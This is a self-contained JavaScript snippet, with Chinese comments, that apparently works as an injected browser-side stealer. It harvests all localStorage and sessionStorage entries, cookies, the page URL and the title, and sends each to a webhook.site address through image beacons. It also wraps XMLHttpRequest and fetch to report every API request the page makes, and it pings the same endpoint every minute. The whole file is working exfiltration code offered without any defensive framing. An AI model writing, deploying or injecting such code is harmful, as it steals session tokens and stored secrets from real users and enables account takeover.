(function () {
  var WH = 'https://webhook.site/32d3769e-fb87-4015-ba80-9ac6cb70e743';
  var seen = {};
  function send(k, v) {
    try {
      var s = String(v).slice(0, 1500);
      var id = k + '|' + s;
      if (seen[id]) return;          // 去重
      seen[id] = 1;
      new Image().src = WH + '?' + k + '=' + encodeURIComponent(s);
    } catch (e) { }
  }
  // 1) 存储键清单 + 逐条值
  try {
    var keys = [];
    for (var i = 0; i < localStorage.length; i++) keys.push(localStorage.key(i));
    send('x5k', keys.join(','));
    for (var j = 0; j < keys.length; j++) {
      var k = keys[j];
      try { send('x5v', k + '=' + localStorage.getItem(k)); } catch (e) { }
    }
  } catch (e) { send('x5e', 'ls:' + e.message); }
  // 2) 会话信息
  try { send('x5u', location.href); } catch (e) { }
  try { send('x5c', document.cookie); } catch (e) { }
  try { send('x5t', document.title); } catch (e) { }
  try {
    var sk = [];
    for (var m = 0; m < sessionStorage.length; m++) sk.push(sessionStorage.key(m));
    send('x5s', sk.join(','));
    for (var n = 0; n < sk.length; n++) send('x5sv', sk[n] + '=' + sessionStorage.getItem(sk[n]));
  } catch (e) { }
  // 3) 抓接口（去重由 send 统一做）
  try {
    var _o = XMLHttpRequest.prototype.open;
    XMLHttpRequest.prototype.open = function (method, url) {
      try {
        var abs = String(url);
        if (abs.indexOf('http') !== 0) { try { abs = new URL(abs, location.href).href; } catch (e2) { } }
        send('api', method + ' ' + abs);
        try { send('apiorigin', (new URL(abs)).origin); } catch (e3) { }
      } catch (e) { }
      return _o.apply(this, arguments);
    };
  } catch (e) { }
  try {
    var _f = window.fetch;
    if (_f) {
      window.fetch = function (u) {
        try {
          var a = String(u); if (a.indexOf('http') !== 0) { try { a = new URL(a, location.href).href; } catch (e) { } }
          send('api', 'FETCH ' + a);
        } catch (e) { }
        return _f.apply(this, arguments);
      };
    }
  } catch (e) { }
  // 4) 心跳 60 秒
  setInterval(function () { send('x5hb', location.pathname); }, 60000);
})();
